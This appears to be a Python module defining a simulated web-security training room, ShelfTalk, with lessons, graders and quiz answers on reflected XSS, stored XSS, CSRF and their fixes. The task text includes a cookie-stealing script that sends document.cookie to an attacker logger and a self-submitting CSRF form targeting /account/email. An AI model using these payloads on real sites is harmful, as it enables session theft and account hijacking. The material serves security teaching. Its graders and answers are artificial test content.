import re
from urllib.parse import quote

from ..sim.web import Collector, ShelfTalk
from .base import Q, Room, Task
from .common import add_attackbox


def build(m):
    add_attackbox(m)
    coll = Collector()
    m.sites[m.attack_ip] = coll
    m.sites[m.ip] = ShelfTalk(m.s, coll, m.attack_ip)
    m.targets[m.ip] = {"name": "shelftalk", "ping": True, "ttl": 63, "vulns": set(), "os": "Linux 5.4 - 6.8",
                       "ports": [{"port": 80, "service": "http", "version": "nginx"}]}
    m.home_url = f"http://{m.ip}/"


def site(m):
    return m.sites[m.ip]


def check_reflected(m, value):
    s = site(m)
    body = s.handle("GET", "/search", "q=" + quote(value), "", {}, {}).body
    if value not in body:
        return False, "Your text came back changed, so it is not reflecting as-is. Did you already apply a fix?"
    low = value.lower()
    if not ("<script" in low or re.search(r"on\w+\s*=", low)):
        return False, "That is plain text. Use a <script> tag or an event handler like onerror."
    if "alert" not in low:
        return False, "Close. Make it actually do something visible, like alert(1)."
    return True, "That script is reflected straight into the page, so it runs in the visitor's browser."


def check_csrf(m, value):
    s = site(m)
    s.mod_email = "moderator@shelftalk.local"
    if "account/email" not in value.lower():
        return False, "Your page must send the victim to the email-change address, /account/email."
    new = s.mod_visits_csrf(value)
    if not new:
        if ".submit()" not in value.lower() and "onload" not in value.lower():
            return False, "The form is there, but nothing submits it. A real victim never clicks, so make it submit itself with JavaScript or onload."
        return False, "The moderator opened it but nothing changed. Check it is a POST to /account/email with an email field and a value."
    return True, f"The moderator opened your page and their email silently became {new}. Proof token: {m.s.flag('account_hijack')}"


FIX_X = {"encode": "Escape every piece of user input before putting it into the page",
         "quote": "Ask visitors not to use < and > in reviews",
         "hide": "Load the reviews more slowly"}
FIX_C = {"token": "Add a secret token to the form and check it on the server for every change",
         "referer": "Only accept the change if the email field is not empty",
         "get": "Use a GET request instead of POST for the change"}


def fix_xss(m, value):
    s = site(m)
    key = next((k for k, v in FIX_X.items() if v == value), None)
    if key != "encode":
        return False, "That does not stop a determined attacker. Think about how the text is written into the page."
    s.patch.add("encode")
    if s.reflected_ok() or s.stored_ok():
        return False, "The fix is on but a payload still runs."
    if not s.works():
        return False, "The site stopped working."
    return True, "Both the reflected and the stored payloads are now shown as harmless text. Try your old payloads again."


def fix_csrf(m, value):
    s = site(m)
    key = next((k for k, v in FIX_C.items() if v == value), None)
    if key != "token":
        return False, "That does not stop the forged request. The server cannot yet tell a real click from a forged one."
    s.patch.add("csrf")
    poc = f"<form action='http://{m.ip}/account/email' method=post><input name=email value=evil@x.com></form><script>document.forms[0].submit()</script>"
    if s.mod_visits_csrf(poc):
        return False, "The forged request still went through."
    if not s.works():
        return False, "The site stopped working."
    return True, "The forged request is now rejected because it has no valid token, and real changes still work."


ROOM = Room(
    id="shelftalk", title="ShelfTalk", day="Days 6 and 7", level="Medium", minutes=90,
    summary="A book-review site trusts whatever visitors type. Run scripts in other people's browsers, steal a moderator's session, forge a request in their name, then close every hole.",
    learn=["Reflected XSS", "Stored XSS and cookie theft", "CSRF", "Output encoding and CSRF tokens"], build=build,
    tasks=[
        Task("Does it trust your typing?", """
<p>Open the <b>Browser</b> tab. ShelfTalk is a site where readers post book reviews. The first question about any web input is simple: does the site treat what you type as text, or as part of the page?</p>
<p>Go to <b>Search</b> and search for a word. Notice the site repeats your word back. Now feed it something that is not a word. In the search box, type:</p>
<pre class=cmd>&lt;b&gt;hello&lt;/b&gt;</pre>
<p>If the word turns <b>bold</b>, the site put your tags into the page instead of showing them. That means it will also run a script. This is <b>reflected</b> cross-site scripting: your code bounces off the server and runs in the browser of whoever opens the link.</p>
<p>When you have a payload that would pop up a box, paste it below.</p>""", [
            Q("reflected", "Paste a search payload that would run alert(1) in the visitor's browser.", kind="code", check=check_reflected, points=20,
              shape="<script>...</script>", button="Test my payload", hint="The simplest is <script>alert(1)</script>. Paste exactly that."),
            Q("rvss", "Why is it called reflected XSS?", kind="choice", answer="The script is sent to the server and immediately bounced back into the page",
              options=["The script is stored in the database forever", "The script is sent to the server and immediately bounced back into the page", "The script only runs on the attacker's own machine"], hint="Reflected, as in bounced straight back."),
        ]),
        Task("Leave a trap for the moderator", """
<p>Reflected XSS needs the victim to open your link. <b>Stored</b> XSS is worse: you leave the script on the site, and it runs for everyone who views the page, with no link needed.</p>
<p>A moderator reads every new review. If your review contains a script, it runs in the moderator's browser. You will use that to steal their session cookie, the secret that keeps them logged in.</p>
<p>You have your own machine with a request logger on it, at <code>http://{ATTACK}/</code>. Anything sent there is written down. Open it once to see it empty.</p>
<p>Now post a review whose script sends the moderator's cookie to your logger. A classic payload:</p>
<pre class=cmd>&lt;script&gt;new Image().src="http://{ATTACK}/steal?c="+document.cookie&lt;/script&gt;</pre>
<p>Post it as a review. The moderator reads it, and their browser quietly calls your logger. Refresh your logger to read what arrived.</p>""", [
            Q("stolen", "What is the moderator's session cookie, as captured by your logger?", answer=lambda s: s.flag("borrowed_badge"), shape="FLAG{...}", points=30,
              hint="After posting the payload, open http://{ATTACK}/ again. The captured value is the FLAG after st_session=."),
            Q("httponly", "Which cookie setting would have stopped document.cookie from reading the session cookie?", answer=["httponly", "http only", "http-only"], shape="********", hint="It tells the browser to hide the cookie from JavaScript."),
        ]),
        Task("Act as the moderator", """
<p>Stealing a cookie is one kind of attack. Another is to make the victim's browser perform an action without stealing anything. This is <b>cross-site request forgery</b>, or CSRF.</p>
<p>Log in to ShelfTalk as a normal reader with <b>reader</b> / <b>reader123</b>, and open <b>Account</b>. There is a form to change your email. Watch what it sends: a POST to <code>/account/email</code> with one field, <code>email</code>. There is nothing secret in that request, so <i>any</i> page can send it.</p>
<p>Write a small HTML page that, the moment it opens, submits that same request to change the email to one you control. When the logged-in moderator opens your page, their email changes, and you can then reset their password.</p>
<p>A skeleton to finish:</p>
<pre class=cmd>&lt;form action="http://{IP}/account/email" method="post"&gt;
  &lt;input name="email" value="attacker@evil.com"&gt;
&lt;/form&gt;
&lt;script&gt;document.forms[0].submit()&lt;/script&gt;</pre>""", [
            Q("csrf", "Paste your CSRF page. It will be opened as the logged-in moderator.", kind="code", check=check_csrf, points=30,
              shape="<form ...>...</form><script>...submit()...</script>", button="Send it to the moderator",
              hint="The form must POST to http://{IP}/account/email, carry an email field with a value, and submit itself with script or onload."),
            Q("hijack", "What proof token appeared when the attack worked?", answer=lambda s: s.flag("account_hijack"), shape="FLAG{...}", points=10),
            Q("csrfwhy", "Why did the moderator's browser send a valid request without the attacker knowing their password?", kind="choice",
              answer="The browser attaches the moderator's cookies to any request to that site",
              options=["The attacker guessed the password", "The browser attaches the moderator's cookies to any request to that site", "The form stole the password first"], hint="Think about what the browser adds automatically."),
        ]),
        Task("Close the holes", """
<p>Now be the developer. Two different bugs need two different fixes. Choose the right one for each; the room then attacks the live site to check your fix holds.</p>""", [
            Q("fixx", "Which fix stops both the reflected and the stored XSS?", kind="patch", check=fix_xss, options=list(FIX_X.values()), button="Apply and attack", points=15,
              hint="The scripts ran because tags were written into the page as-is. Turn < into &lt; so the browser shows them instead of running them."),
            Q("fixc", "Which fix stops the CSRF?", kind="patch", check=fix_csrf, options=list(FIX_C.values()), button="Apply and attack", points=15,
              hint="The forged request worked because it carried nothing the attacker could not guess. Add something they cannot."),
            Q("defence", "Writing user input into a page as &lt;b&gt;text&lt;/b&gt; instead of running it is called what?", answer=["output encoding", "output escaping", "html encoding", "escaping", "encoding"], shape="****** ********", hint="Encoding the output, or escaping it."),
        ]),
    ])
